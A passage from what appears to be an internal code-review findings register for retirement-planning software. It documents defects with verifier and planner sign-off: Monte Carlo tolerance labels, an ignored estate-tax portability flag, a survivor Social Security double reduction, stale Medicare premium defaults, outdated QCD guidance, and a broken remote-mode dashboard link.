- **Jurisdiction / rule year / assumptions:** not applicable · not applicable (modeling method) · Static review: whether the pressure:0.7 and pressure:0.8 shapes have a deterministic base shortfall (and so get flagged) was not checked by running them, so confidence is low (register value). Authority: internal measurement (the WI-036 paired-path study), not verified for funded-but-at-risk plans. Rule status: modelling method, configurable through mc_engine_mode. No outside professional review applies; the owner and the financial planner validate the model. Not legal, tax or advice content.
- **Options:**
  1. Option A: run the exact scalar engine as the engine of record for any displayed headline when vectorized success is below a threshold (for example 90%) or the base plan has a shortfall. Most accurate; slower builds for at-risk plans only.
  2. Option B: implement funded-as-asked replay (WI-036 option 2) so replay funds the full sampled need, then rerun the paired-path study across the pressure shapes. Fixes the number; moves golden masters and optimizer results.
  3. Option C (stop-gap): grant TOLERANCE_BOUNDED only when the headline is at least about 95%. Show 'approximate, may be optimistic' below that, and run mc_scalar_spotcheck automatically for at-risk plans. Disclosure only; the number stays biased.
- **Recommendation:** Ship Option C now so no at-risk plan carries an untested tolerance claim. Then decide between A and B as the real fix. Planner sign-off is needed before golden re-pins.
- **Dependencies:** Owner decision on WI-036 options 2 and 3; Golden-master re-pin discipline (FINANCIAL_METHODS D8)
- **Implementation considerations:** Add the pressure:0.7:150000 and pressure:0.8:175000 shapes to the label test so a funded-but-at-risk plan cannot be labelled tolerance-bounded. Under option A, keep the 81-call claim-age sweep on the vectorized engine but rank its results using a scalar check of the winner.
- **Risk of change:** Medium: changes headline numbers and optimizer choices, and moves golden masters. Option C changes labels only.
- **Verification method:** Rerun tools/measure_mc_paired_path.py for the pressure shapes after the change. Assert the label is not TOLERANCE_BOUNDED when the paired gap exceeds the tolerance, and that the headline is within tolerance of scalar after option A or B.
- **Verifier's assessment:** Mechanics confirmed. src/planning_engines.py:3086-3133 (monte_carlo) makes vectorized the default. src/engine_sections/monte_carlo_headline.py:642,936-945 sets BASE_PLAN_SHORTFALL only when a deterministic row has unfunded_gap > $1, and labels everything else TOLERANCE_BOUNDED. src/governance.py:64-76 then tells the user the headline is 'tested to stay within' the tolerance. The test at tests/test_mc_headline_paired_path_default_tier_regression.py:48-60 checks only baseline_balanced_couple and pressure:0.6, and WI-036 (lines 20-75, item 1) admits the agreement evidence comes from 100%-success shapes. The central harm is not shown, though. WI-036 item 2 puts all the pressure shapes, 0.7 and 0.8 included, under 'Households whose base plan runs into shortfall', so those shapes very likely get BASE_PLAN_SHORTFALL and the governance text calling the figure an upper bound (governance.py:70-71). That mitigation is in the code. The worked example ('75% under a within-8-points label when exact is about 58%') therefore has no measured household behind it. What survives is an evidence gap: no funded-but-at-risk household (exact success around 60-90% with no deterministic gap) has been measured, so the tolerance claim is unproven there. It is not shown to be wrong. The finding's own assumptions say this was not checked, so severity drops from high to medium and confidence to low. Small correction: the tolerance history was 10, then 5, 6 and 8 (planning_engines.py:2990-3004). It is still a fair point that the 8pp band was widened to fit one fixture. BACKLOG.md:33 (QA-006, 14-18pp bias) supports an open level-bias concern, but that row may be stale given the 6.25pp gate reading in the planning_engines comment. Option C fits as a stop-gap. The label test should add a funded-but-at-risk shape, which needs a run to identify one.
- **Orchestrator note:** Verifier lowered severity to medium and confidence to low: the at-risk pressure shapes measured in WI-036 are very likely flagged BASE_PLAN_SHORTFALL already. What remains is an evidence gap for funded-but-at-risk households. The title, worked example and tolerance history were corrected at planner sign-off (PL-07).
- **Planner sign-off note:** The deterministic engine runs at expected returns, and base-plan shortfall is flagged only when that projection has an unfunded gap (src/engine_sections/monte_carlo_headline.py:936-945). Most plans with a Monte Carlo success rate of 60 to 90% are therefore funded deterministically and labelled TOLERANCE_BOUNDED. The untested class is probably the usual at-risk case, which justifies keeping W1-08 at P1 despite low confidence. Severity and priority unchanged. Dissent recorded in section 14.
- **Linked implementation items:** W1-08, W0-03, W4-07

### R1214-FIN-02 — The federal 'portability enabled' setting is shown in reports but has no effect on the federal estate tax

- **Expert:** financial_planner · **Category:** estate-correctness · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/parsing/estate_planning.py:47-54, 79, 113` — parse estate section — src/parsing/estate_planning.py:52-54 — the blank federal exemption defaults to the per-person amount doubled for a couple, which presumes a portability election. Line 79 parses federal_portability_enabled; line 113 only passes it through.
  - `src/after_tax.py:733-791` — estimate_terminal_estate_tax — src/after_tax.py:755-781 — estimate_terminal_estate_tax — federal tax = 40% of (total_nw + business − combined indexed exemption). federal_portability_enabled is never read.
  - `tests/test_engine_conventions_home_sale_vehicle_housing_estate_unit.py:93-101` — test_x_estate_counts_the_bypass_trust_federally_and_the_business_once — tests/test_engine_conventions_home_sale_vehicle_housing_estate_unit.py:100-101 — the test asserts the same tax with portability False as with True.
  - `tests/test_fin009_credit_shelter_estate_tax_pin_regression.py:1-25, 61-69` — test_cst_without_portability_is_not_subtracted — tests/test_fin009_credit_shelter_estate_tax_pin_regression.py:15-25 — the docstring says the no-portability result 'happens to equal' the hand value. Lines 61-69 pin on == off.
  - `documentation/FINANCIAL_METHODS.md:105-106` — B2, B3 — documentation/FINANCIAL_METHODS.md:105-106 — DSUE, portability and exemption derivation still await estate-attorney sign-off.
- **Observed behavior:** With portability FALSE, a married household's survivor still gets both spouses' federal basic exclusions: $30M in 2026 with the first death's share frozen as DSUE. The workbook and Build History still print 'portability off'. Examples (2026 values, no indexing, no CST, first death before the terminal year): a $25M survivor estate shows $0 of federal tax with the flag on or off, where about $4.0M is due without portability; a $35M survivor estate shows $2.0M, where about $8.0M is due without portability. Growth of the credit-shelter trust after the first death also stays inside the federal base.
- **Impact:** Any couple whose survivor estate is above one indexed exclusion (about $15M combined in 2026), and who did not elect portability or who model that choice, gets a misstated federal estate tax and post-tax inheritance. Between about $15M and $30M the model shows $0 where up to about $6M is due, a silent zero; above about $30M the gap is a constant 40% of one exclusion, about $6M in 2026 dollars. The input invites a comparison that silently returns identical numbers.
- **Affected workflows:** Estate sheet and post-tax inheritance; Roth optimizer estate-tax penalty (estimate_terminal_estate_tax is shared); Survivor / second-death scenarios; Build History estate summary
- **Root cause:** The portability flag was added as a disclosure field. The exemption arithmetic always assumes a timely election (FIN-007/FIN-009 decisions pending attorney review).
- **Jurisdiction / rule year / assumptions:** US federal (IRC 2010(c), 2010(c)(4)-(5)) · 2026 ($15,000,000 per person under P.L. 119-21); 2027 row $15,480,000 unverified by this reviewer · Hard-coded logic; the exemption comes from dated sourced rows. Authority: statute (authoritative); the model's treatment is unverified pending attorney review. Arithmetic defect, separate from advice suitability. Professional (estate attorney) review required.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** When federal_portability_enabled is FALSE and a first death has occurred before the terminal year, limit the survivor's exemption to their own indexed exclusion. Keep any first-death use (for example CST funding) out of the survivor estate. Until then, either hide the input or show a notice that portability is always assumed. Route the arithmetic to the estate attorney with B2/B3.
- **Dependencies:** Estate-attorney sign-off on B2/B3 (FINANCIAL_METHODS.md:105-106)
- **Implementation considerations:** indexed_federal_estate_exemption (src/core.py:1521-1545) already splits the exemption per person after the first death, so the no-portability path drops the DSUE term. The shared function also feeds the Roth optimizer, so measure golden deltas.
- **Risk of change:** Low for default plans (portability TRUE by default); changes results only for plans that set it FALSE.
- **Verification method:** Hand-computed pins with brk_inf = 0 (or the indexed amounts stated explicitly) and the first death before the terminal year, because indexed_federal_estate_exemption splits the exemption only when first_death_year < target_year (src/core.py:1539-1545). 2026 single exclusion $15M, couple, no CST: a $25M survivor estate gives $4.0M with portability off and $0 with it on; a $35M survivor estate gives $8.0M off and $2.0M on. Add a CST case with post-death growth after attorney review. These pins replace the tests that pin on == off.
- **Verifier's assessment:** Confirmed from files opened. src/parsing/estate_planning.py:52-54 doubles the per-person exclusion for a couple, and the comment says this 'presumes a timely portability election'. Line 79 parses federal_portability_enabled and line 113 only passes it through. src/after_tax.py:733-791 (estimate_terminal_estate_tax) never reads the flag. src/core.py:1532-1545 (indexed_federal_estate_exemption) says outright 'A timely portability election is assumed'. A grep of src finds the flag only in report display (src/reporting/sheets_summary_builder.py:461, src/report_compute.py:114). The tests pin on == off: test_engine_conventions...:100-101 and test_fin009...:61-69, whose docstring says the off case 'happens to equal' the hand value. So the setting is shown to users but has no effect, a real correctness and disclosure defect. Jurisdiction and rule year are stated (US federal IRC 2010(c), 2026 $15M row; the reference row is at tax_law_v10.json:2570). Caveat: the $8.0M vs $2.0M example assumes no CST. With a CST and portability off, the classic bypass-trust result needs attorney arithmetic (B2/B3 pending). Medium is right: portability defaults to TRUE (src/parsing/estate_planning.py:79), so only plans that set it FALSE are affected. For those plans, any survivor estate above one indexed exclusion (about $15M combined in 2026) is misstated, not only estates above $30M (corrected at planner sign-off, PL-02).
- **Planner sign-off note:** PL-02 (upheld on re-verification): the affected population is any couple whose survivor estate exceeds one indexed exclusion. Between $15M and $30M the error is a silent $0, which strengthens the case for shipping the W1-05 notice early. Severity stays medium.
- **Linked implementation items:** W0-04, W1-05, W4-09

### R1214-FIN-03 — Survivor Social Security is reduced twice when the deceased claimed early and the survivor starts before full retirement age

- **Expert:** financial_planner · **Category:** benefits-correctness · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/projection_stages/income.py:526-546` — _survivor_base_and_reference_year — src/projection_stages/income.py:535-539 — _survivor_base_and_reference_year — when the deceased had already claimed, the base is max(deceased's claimed amount, 82.5% of PIA). This is the RIB-LIM cap, used as the base.
  - `src/projection_stages/income.py:548-574` — survivor benefit block — src/projection_stages/income.py:557-559 and 568-570 — that capped base is then multiplied by ss_survivor_reduction_factor (71.5% at age 60, rising to 100% at FRA). The start age is fixed at max(60, age the year after death), so a survivor widowed before 60 is forced to start at 60 with the full reduction.
  - `src/projection_stages/social_security_factors.py:34-46, 82-107` — fra_for_birth_year, ss_survivor_reduction_factor — src/projection_stages/social_security_factors.py:97 — the survivor reduction uses the retirement FRA from fra_for_birth_year (lines 34-46), not SSA's survivor FRA table, which is two birth cohorts later for people born 1955-1961.
  - `src/projection_stages/income.py:557-561, 568-572` — survivor benefit block — The survivor start age is max(60.0, death year + 1 − survivor birth year) and the reduction factor from it is applied every year; lines 561 and 572 take max(own benefit, survivor benefit with that locked factor). No configuration key sets a survivor start age.
- **Observed behavior:** SSA computes the survivor benefit as the deceased's PIA reduced for the survivor's age, then limited to the larger of the deceased's actual benefit or 82.5% of PIA. The code applies the age reduction to the already-capped amount. Example: PIA $2,000; deceased claimed at 62 and received $1,400; survivor starts at 60. SSA gives min($2,000 x 0.715, $1,650) = $1,430 a month; the model gives $1,650 x 0.715 = $1,180, about $3,000 a year less for life, plus COLA. A survivor starting at 64 is understated about $200 a month. Separately, the survivor reduction factor is fixed once at max(60, the survivor's age in the year after the death) and applied for life. w_ss = max(own, survivor) still uses that locked factor, so the model never lets a survivor take their own benefit first and switch to an unreduced survivor benefit at survivor full retirement age.
- **Impact:** Survivor income is understated in the early-widowhood scenarios that survivor planning exists for. The surviving household then draws more from its portfolio, which pushes taxes and failure risk up and can tilt claim-age and Roth recommendations. The direction is conservative, but the amounts are material and permanent.
- **Affected workflows:** Survivor household projection (either spouse's death); Social Security claim-age sweep (survivor value of delaying); Monte Carlo survivor buckets; Life insurance need / survivor cash flow
- **Root cause:** The RIB-LIM limit is treated as the benefit base instead of a ceiling on the age-reduced widow(er) benefit. The survivor FRA is approximated by the retirement FRA.
- **Jurisdiction / rule year / assumptions:** US federal (Social Security Act sec. 202(e)/(f); SSA POMS RIB-LIM) · Current SSA rules (not year-specific) · Hard-coded formula. Authority: statute and SSA POMS (authoritative); implementation unverified. Arithmetic defect; whether to claim survivor benefits early is a separate suitability question. A benefits-counselor or planner review of the fix is recommended. Start-age and switch assumption (widened at planner sign-off, PL-03): the model fixes the survivor start at max(60, age the year after death) and locks the reduction for life, so it never models taking one's own benefit first and the survivor benefit unreduced at survivor full retirement age, which SSA allows. In that switch case survivor income is understated further: in the example above extended to a survivor with own PIA $1,200 claimed at 62, about $220 a month remains understated after survivor full retirement age even after the formula fix. The reverse switch (survivor benefit first, own benefit with delayed credits later) is already captured by the max(). This assumption goes to the W0-04 benefits review; SSA's switching rule was not checked against a primary document in this run.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** For a deceased who had already claimed below PIA, compute widow_benefit = max(PIA, deceased's actual benefit) x survivor_reduction(age, survivor FRA), then cap it at max(deceased_benefit, 0.825 x PIA). Apply that RIB-LIM ceiling only when the deceased's benefit is below PIA; when the deceased claimed at or after FRA the base includes delayed credits and no ceiling applies, so the result for a survivor at FRA is unchanged (for example 1.24 x PIA for a deceased who claimed at 70). Use SSA's survivor FRA table for the reduction. Separately, put the forced start at 60, the locked reduction and the missing own-benefit-first switch to the W0-04 benefits review; modelling a survivor-benefit start age or switch is a scope addition.
- **Dependencies:** Planner sign-off before the golden re-pin (FINANCIAL_METHODS D8); W0-04 benefits review answer on the survivor start age and the own-benefit-first switch; if it changes the assumption, a second golden re-pin is accepted (W4-10)
- **Implementation considerations:** The change is local to income.py:526-574 and social_security_factors.py. The ss_surv percentage policy and survivor_benefit_uses_deceased_claim_age override stay as they are. Add hand-computed cases for survivor ages 60, 64 and FRA, with the deceased claiming at 62, at FRA and at 70; the deceased-at-70, survivor-at-FRA case must stay at 1.24 x PIA. The died-before-claiming branch (income.py:540-546) is not changed by the formula fix and should be checked in the same pass. Any start-age or switch change after W0-04 is a separate item (W4-10).
- **Risk of change:** Low to medium; raises survivor income only in early-claim, early-survivor cases and moves golden masters for those fixtures.
- **Verification method:** Unit pins against SSA POMS RS 00615.320 examples (or SSA calculator output) for the three age combinations above. Check that no survivor case changes when the survivor starts at FRA or later, including a deceased who claimed at 70 (survivor at FRA keeps 1.24 x PIA). The own-benefit-first switch scenario is documented as a known gap until W0-04 answers.
- **Verifier's assessment:** Confirmed. src/projection_stages/income.py:535-539 returns max(record_monthly_claim, 0.825*PIA) as the base when the deceased had already claimed. Lines 557-559 and 568-570 then multiply it by ss_survivor_reduction_factor, so the RIB-LIM ceiling is used as the base and reduced again. I checked the arithmetic by hand (PIA $2,000, deceased got $1,400 at 62, FRA 67). For a survivor starting at 60, SSA gives min(1430, 1650) = $1,430 and the model gives 1650 x 0.715 = $1,180. At 64 the factor is 1 - 0.285 x 3/7, about 0.878, so SSA gives $1,650 and the model about $1,449, roughly $200 less a month. At FRA both give $1,650. For a deceased who claimed at or after FRA, max() picks the actual benefit, which matches SSA. So the defect is limited to an early-claiming deceased with a survivor starting before FRA, as the finding says. src/projection_stages/social_security_factors.py:34-46,97 uses the retirement FRA for the survivor reduction, which differs from SSA's survivor FRA for the 1955-1961 cohorts. The start age is forced to max(60, age the year after death) (income.py:557,568). Jurisdiction and rule basis are stated. The understatement runs in the conservative direction, but it is material and lasts for life, so medium stands.
- **Planner sign-off note:** PL-03 partially upheld. Accepted: the widened start-age and switch assumption, its routing to W0-04 and section 11, and the re-pin dependency (W1-09 states that a second re-pin is accepted, run as W4-10). Not accepted as stated: the relayed formula min(PIA x reduction, max(deceased's benefit, 0.825 x PIA)) drops delayed credits when the deceased claimed after FRA and would break W1-03's 'no change at or after FRA' exit criterion; the conditional form above is recorded instead. W1-03 can proceed. The relayed formula position does not replace the W0-04 benefits review.
- **Linked implementation items:** W0-04, W1-03, W1-09, W4-10

### R1214-FIN-04 — The default Medicare Part B premium is the 2025 figure, the verified premium rows in the reference data are never used, and the Part D and out-of-pocket fallbacks disagree with the schema

- **Expert:** financial_planner · **Category:** healthcare-data-currency · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/parsing/client_sections.py:440-443` — c['partb'], c['partd'], c['partg'], c['oop'] — src/parsing/client_sections.py:440-443 — Part B falls back to $185 a month, Part D to $40, Part G to $0 and the out-of-pocket cap to 8000 when the plan row is blank. These read through _v/_n with literal defaults, not through the schema-default helper _nd (src/data_io.py:353-363).
  - `reference_src/schema.csv:323-326` — part_b_base_premium_monthly, part_d_base_premium_monthly, part_g_base_premium_monthly, annual_oop_estimate_today — reference_src/schema.csv:323-326 — schema defaults are $185 (Part B), $55 (Part D), $0 (Part G) and $10000 (out-of-pocket cap, described as 'a cap/reference, not a standalone expense'). The parser and the schema disagree on Part D and on the out-of-pocket cap.
  - `reference_src/tax_law_v10.json` — part_b_base_premium_monthly rows — reference_src/tax_law_v10.json — part_b_base_premium_monthly is $202.90 for 2026 (verified) and $209.40 for 2027 (verified); part_d_base_premium_monthly is $38.99 (2026). A grep of src finds no engine reader for these rows (only plan_label_rules and limitation_notices).
  - `src/projection_stages/medicare_premiums.py:35-56` — wellness_premium_for_age — src/projection_stages/medicare_premiums.py:52-56 — premiums = plan c['partb'] x 12 x medical inflation compounded from plan_start. The IRMAA surcharges, by contrast, come from the dated 2026/2027 rows (src/tax_kernel.py:129-153).
  - `documentation/FINANCIAL_METHODS.md:92` — A20 — documentation/FINANCIAL_METHODS.md:92 (A20) — 'Part B $185, Part D $55 per person monthly defaults; no reference backing ... Nothing flags stale premiums'.
  - `src/projection_stages/spending_and_rmd.py:679-712` — oop_yr / wellness detail cap — The out-of-pocket value caps the non-premium wellness detail budgets (medical, dental, vision, Rx/OTC, other); it is halved when one spouse is alive. It is not a standalone expense.
- **Observed behavior:** A plan that leaves the Medicare premium rows blank (or carries the schema default) prices Part B at $185 a month in 2026 instead of the $202.90 standard premium, and grows that understated base with medical inflation. The yearly-check list added in PR #595 reads the tax dashboard rows, not these household premium rows, so nothing prompts an update.
- **Impact:** Healthcare spending is understated by (202.90 − 185) x 12 = $214.80 per Medicare enrollee a year in 2026 (about $430 for a couple), compounding with medical inflation over the retirement horizon. The IRMAA surcharge (dataset) and base premium (plan) also come from different vintages. The SEHI and itemized medical deductions inherit the low base. When the out-of-pocket row is blank, the cap falls to $8,000 instead of the schema's $10,000; that understates non-premium medical spending only for households whose wellness detail budget exceeds $8,000.
- **Affected workflows:** Healthcare and Medicare cost projection; SEHI deduction source; Itemized medical deduction; Spending need and Monte Carlo
- **Root cause:** Household premium inputs were kept as plan rows with hard-coded defaults. The reference rows added for IRMAA were never wired in as the default.
- **Jurisdiction / rule year / assumptions:** US federal (Medicare Part B, CMS annual notice) · 2026 ($202.90); 2027 row $209.40 is after this reviewer's knowledge cutoff and was not independently verified · Default is hard-coded. The reference rows are sourced (CMS fact sheet, marked verified). Arithmetic and data currency issue, not advice. No professional review needed beyond the routine annual CMS update. Planner assumption (PL-05, not assessed): Part G / Medigap defaults to $0 in both the parser and the schema (schema.csv:325); this varies by household and is linked to FINANCIAL_METHODS A20 and C8. It is not raised as a finding. FINANCIAL_METHODS C8 documents a $10,000 out-of-pocket cap, so the parser's 8000 is the outlier.
- **Options:**
  1. Option A: when the plan row is blank, default Part B to the dated part_b_base_premium_monthly row for the projection year, indexed after the latest row. Keep an explicit plan value as an override.
  2. Option B: keep plan rows but add them to the yearly-check / attention provider, and flag a value below the current standard Part B premium.
  3. Option C: update only the schema and parser defaults to the 2026 values each autumn. Least work, but stays manual.
- **Recommendation:** Option A with B's flag. Part B is a uniform statutory amount, so the reference row is the right default. Part D and Medigap vary by plan and should stay household inputs. Align the parser fallbacks for Part D and the out-of-pocket cap with the schema, ideally by reading Part D, Part G and out-of-pocket through the schema-default helper _nd.
- **Dependencies:** none
- **Implementation considerations:** Decide whether an explicit plan value equal to the old default ($185) is treated as 'blank'. Use a migration notice rather than silently overriding. The default changes golden fixtures that rely on blank premiums.
- **Risk of change:** Low; raises healthcare costs modestly for plans using defaults.
- **Verification method:** Unit test: a blank-premium plan with plan_start 2026 yields Part B of $202.90 x 12 per enrollee in 2026 and the 2027 row in 2027. A blank-row plan yields c['partd'] == 55 and c['oop'] == 10000, and an explicit plan value still overrides both. Attention provider test: a plan Part B below the current row is listed.
- **Verifier's assessment:** Confirmed. src/parsing/client_sections.py:440-441 falls back to Part B $185 and Part D $40. reference_src/schema.csv:323-324 defaults to $185 and $55, so the Part D defaults disagree. reference_src/tax_law_v10.json has part_b_base_premium_monthly at 202.9 for 2026 and 209.4 for 2027 (both 'verified'), and part_d at 38.99 for 2026. A grep of src finds no engine reader for these rows: only the src/plan_label_rules.py:35-36 label mapping and src/limitation_notices.py:273, which rolls up Part D status for the N7 notice. Only client_sections.py:440 assigns c['partb']. src/projection_stages/medicare_premiums.py:52-56 compounds c['partb'] with medical inflation. FINANCIAL_METHODS.md:92 (A20) records the same gap. The shortfall works out to (202.90 - 185) x 12 = $214.80 per enrollee per year. I did not verify the claim about the PR #595 yearly-check list. The finding states jurisdiction and rule year and flags the 2027 row as not independently verified. A gap of about $430 a year per couple, compounding, supports medium, though low-to-medium would also be defensible.
- **Planner sign-off note:** PL-05 (upheld): scope widened to the out-of-pocket fallback, gap figures corrected to $214.80 and about $430, Part G $0 recorded as an unassessed planner assumption. Severity stays medium on the Part B gap.
- **Linked implementation items:** W1-06, W1-09, W2-06

### R1214-FIN-06 — The Charitable Giving workbook sheet hard-codes old and wrong QCD and deduction guidance

- **Expert:** financial_planner · **Category:** workbook-financial-content · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/reporting/sheets_strategy.py:1270-1296` — build_sheet_charitable_giving — src/reporting/sheets_strategy.py:1293-1296 — the QCD row reads 'After RMD start age (<birth year + RMD age>) ... up to $108K/person/yr' and the Recommended column is the literal '★ PRIMARY — 2037+'. The Cash row (around line 1286) says 'Deductible only if itemizing'.
  - `src/core.py:1182-1194` — qcd_eligible_from_year — src/core.py:1182-1194 — the engine itself allows QCDs from age 70½, which is earlier than the 73/75 RMD start age.
  - `reference_src/tax_law_v10.json` — qcd_annual_limit — reference_src/tax_law_v10.json — qcd_annual_limit is $111,000 for 2026 and $114,000 for 2027; $108,000 is the 2025 figure.
  - `src/projection_stages/roth_conversion_and_agi_tax.py:59-64, 962-967` — nonitemizer_charitable_deduction — src/projection_stages/roth_conversion_and_agi_tax.py:59-64 — the engine applies the 2026+ non-itemizer cash-gift deduction ($1,000/$2,000), which contradicts the sheet's 'only if itemizing'.
- **Observed behavior:** Every household's workbook says QCDs become available only at the RMD start age, quotes the 2025 limit, and recommends QCDs from '2037+'. That year matches one specific birth year plus 75, not the reader's own dates. The sheet also says cash gifts help only itemizers. The engine models all three rules correctly, so the sheet contradicts the projection.
- **Impact:** A reader aged 70½ to 74 (to 75 for 1960+ births) is told QCDs are not yet available and may give cash instead. That loses the AGI exclusion that lowers IRMAA, Social Security taxation and the senior-deduction phase-out. The hard-coded year is wrong for every other household.
- **Affected workflows:** Workbook Charitable Giving sheet; QCD planning; Charitable strategy guidance
- **Root cause:** Static explanatory text in the sheet builder was written for one household and one tax year, and was never tied to qcd_eligible_from_year, qcd_annual_limit or the OBBBA rules.
- **Jurisdiction / rule year / assumptions:** US federal (IRC 408(d)(8); IRC 170(p) as added by P.L. 119-21) · 2026 (QCD limit $111,000; non-itemizer deduction from 2026) · Hard-coded text, whereas the engine values are sourced from dated rows. Authority: statute (authoritative). This is a guidance-accuracy defect in displayed text. No professional review needed for the fix itself.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Generate the QCD row from qcd_eligible_from_year (per member) and qcd_annual_limit(plan_start), and compute the 'Recommended' year from the plan. Update the Cash row for IRC 170(p) and the 0.5%-of-AGI itemizer floor. Grep the reporting layer for other literal years and limits.
- **Dependencies:** none
- **Implementation considerations:** Display-only; no engine change. The same sheet builder file also prints 'Post-RMD — no conv' for years after member 1's RMD age (around line 1155), although conversions remain allowed after the RMD is taken. Review that wording in the same pass. The QCD row at src/reporting/sheets_strategy.py:1293 also bases its text on member 1's single rmd_start_age; the per-member rebuild from qcd_eligible_from_year removes that use. The related RMD Audit sheet defect (R1214-FIN-09) is fixed in the same work item, W1-07.
- **Risk of change:** Low; workbook text only.
- **Verification method:** Workbook build for fixtures with members born 1955 and 1962. Assert the QCD row shows each member's 70½ year and the current-year limit, and that no literal '2037' remains in src/reporting.
- **Verifier's assessment:** Confirmed in src/reporting/sheets_strategy.py:1286-1296 (build_sheet_charitable_giving). The Cash row says 'Deductible only if itemizing', and the QCD row says 'After RMD start age (h_dob_yr + rmd_start_age ...)' and 'up to $108K/person/yr', with the literal '★ PRIMARY — 2037+' in the Recommended column. src/core.py:1182-1194 (qcd_eligible_from_year) gates QCDs at 70½. reference_src/tax_law_v10.json has qcd_annual_limit at 108000 (2025), 111000 (2026) and 114000 (2027). src/projection_stages/roth_conversion_and_agi_tax.py:59-64 applies the IRC 170(p) non-itemizer deduction from 2026. One precision note: the RMD-age year in the 'Best Used When' cell is computed per household; only the '2037+' recommendation year and the $108K limit are literal. Jurisdiction and rule year are stated. The text gives wrong guidance on timing that can cost the AGI exclusion for ages 70½ to 74 or 75, so medium is reasonable even though the fix is display-only.
- **Linked implementation items:** W1-07

### R1214-UX-01 — Plan Status "Open tax-law dashboard" leads nowhere in remote mode, and nowhere on the desktop when the Admin app is stopped

- **Expert:** usability_accessibility · **Category:** workflow / error handling · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/attention.py:66-81` — _tax_items — Tax items are created with step "start" and dismiss keys, so every user who passes the manage_clients check gets them
  - `src/permissions.py:6-17` — LOCAL_PERMISSIONS / UserContext.can — Every user, remote workers included, has manage_clients, so _skipped() in attention_routes.py never filters tax items out
  - `src/server/attention_routes.py:9-24` — _skipped, attention_check — Tax items are hidden only from users who lack manage_clients
  - `frontend/js/dashboard_decomp_attention.js:14-19` — atItemHtml — An item whose go.step is "start" gets the button openSystemConfigurationConsoleAt('system_configuration') labelled "Open tax-law dashboard"
  - `frontend/js/dashboard_decomp_checklist_closeout.js:341-362, 1300` — openSystemConfigurationConsole, openSystemConfigurationConsoleAt — In a browser this sets location.href = "/system-configuration"; on the desktop it calls pywebview navigate
  - `src/server/admin_routes.py:62-75` — admin_index — /system-configuration is declared remote=REFUSED_OPERATOR
  - `src/server/app_core.py:1194-1198` — remote gate — A refused route answers 403 JSON {success:false, error: DISABLED_FEATURE, remote_mode:true}. On a page navigation the browser shows that raw JSON in place of the planner
  - `src/remote_mode.py:192` — DISABLED_FEATURE — The text is "This feature is not available on the server."
  - `src/gateway/app.py:350-365` — gate — A path that is not a gateway or admin path is forwarded to the worker, so the worker's 403 JSON reaches the user
  - `frontend/js/remote_mode.js:14-16` — HIDE — openSystemConfigurationConsole is hidden only inside a .feature-card. The attention list item is an <li>, so the button stays visible in remote mode
  - `src/desktop_api.py:122-131` — DesktopApi.navigate — On the desktop the system browser opens request_open_url(...) or the plain http://127.0.0.1:5056/
  - `src/http_runtime/local_token_gate.py:200-212` — request_open_url — Returns None when the Admin app is not answering, so the browser is sent to a port with nothing listening, and the planner shows no message
- **Observed behavior:** For a yearly tax-value check, the Plan Status "Needs your action" list offers "Open tax-law dashboard". A remote user who clicks it leaves the planner (after a detour to Data & Backups) for a page of raw JSON. A desktop user whose Admin app is not running gets a browser connection error, and the planner shows no message. Remote users are also asked to "Mark as checked" install-wide tax tables that only the operator can review.
- **Impact:** Remote users reach a dead end, leave the page they were on, and are prompted to approve values they cannot check. Desktop users get a failure with no explanation. This undermines the trust the new needs-your-action list is meant to build.
- **Affected workflows:** Plan Status needs-your-action list; Remote planner session; Desktop yearly tax-value review
- **Root cause:** The tax provider and the button assume a single local operator. Remote mode hides refused controls with a CSS list keyed on container classes, not on the action, and the desktop hand-off has no fallback message.
- **GitHub context:** PR #595 (confirmed)
- **Options:**
  1. Skip the tax provider for remote sessions (or for any user who cannot open the Admin app), and in the desktop hand-off show an in-app message when the Admin app is not running
  2. Keep tax items for everyone, but in remote mode replace the button with plain text ("Your administrator reviews these values") and remove Mark as checked
  3. Add a planner-side read-only tax-value view that every mode can open
- **Recommendation:** Option 1. Gate _tax_items on remote mode (or on an explicit operator capability) on the server, and make openSystemConfigurationConsole check that the Admin app is reachable and call showMessage with the launcher name when it is not.
- **Dependencies:** Architect: remote capability model (manage_clients is granted to everyone by permissions.py)
- **Implementation considerations:** Decide the gate on the server, so that nav badge counts and the list agree. Do not rely on adding another selector to remote_mode.js HIDE.
- **Risk of change:** Low. It touches one provider and one navigation helper.
- **Verification method:** Gateway e2e test: a remote member with a stale tax row sees no tax item, or sees no button. Desktop: with the Admin app stopped, clicking the button shows an in-app message. Static check that /system-configuration is never a navigation target in remote mode.
- **Verifier's assessment:** I opened all the cited code and it holds. src/server/security_audit.py:87-88 (_current_user) always returns a local advisor. permissions.py:6-17 grants manage_clients to every user, so attention_routes.py:9-15 _skipped() never removes tax items. dashboard_decomp_attention.js:14-19 renders 'Open tax-law dashboard' for go.step 'start', and dismissals are allowed for tax items, so remote users also get 'Mark as checked'. In a browser, openSystemConfigurationConsole (checklist_closeout.js:341-362) sets location.href to /system-configuration. That route is REFUSED_OPERATOR (admin_routes.py:62-63). The worker gate (app_core.py:1194-1196) answers with 403 JSON DISABLED_FEATURE, and the gateway forwards that response (gateway/app.py:365). remote_mode.js HIDE (lines 14-16) only covers .feature-card containers and a[href="/system-configuration"], so a button inside an <li> stays visible. Desktop: DesktopApi.navigate (desktop_api.py:122-131) opens request_open_url(...) or the plain :5056 URL, and request_open_url (local_token_gate.py:200-212) returns None when the Admin app does not answer. The browser therefore goes to a dead port, and the server-side _HAND_OFF_PAGE in admin_routes.py is never shown on this path. One sub-claim is not verified: I did not open navigateTo, so the 'detour to Data & Backups' is unchecked. Medium is the right severity: this is a broken workflow, with no data loss.
- **Orchestrator note:** Conflict C1 with R1214-ARC-02: ARC-02 recommends deleting attention_routes._skipped as dead code; UX-01 needs a real server-side gate for tax items. Decision: replace _skipped with a remote-mode (or explicit operator-capability) gate rather than delete it outright (W2-03 after W2-02).
